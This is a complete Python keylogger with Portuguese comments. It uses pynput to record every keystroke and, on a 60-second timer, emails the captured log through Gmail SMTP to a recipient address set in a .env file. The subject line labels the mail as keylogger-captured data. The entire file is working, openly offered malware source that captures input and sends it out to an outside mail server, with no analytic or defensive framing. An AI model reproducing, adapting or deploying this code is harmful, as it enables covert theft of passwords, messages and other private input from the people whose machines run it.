from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import os
from dotenv import load_dotenv

load_dotenv()

log = ""

# CONFIGURAÇÕES DE E-MAIL (lidas do arquivo .env)
EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM")
EMAIL_DESTINO = os.getenv("EMAIL_DESTINO")
SENHA_EMAIL = os.getenv("SENHA_EMAIL")

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO
        try:
            with smtplib.SMTP("smtp.gmail.com", 587) as server:
                server.starttls()
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
        except Exception as e:
            print("Erro ao enviar:", e)

        log = ""

    # Agendar o envio a cada 60 segundos
    timer = Timer(60, enviar_email)
    timer.daemon = True
    timer.start()

def on_press(key):
    global log
    try:
        if key.char:
            log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        elif key == keyboard.Key.esc:
            return False

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
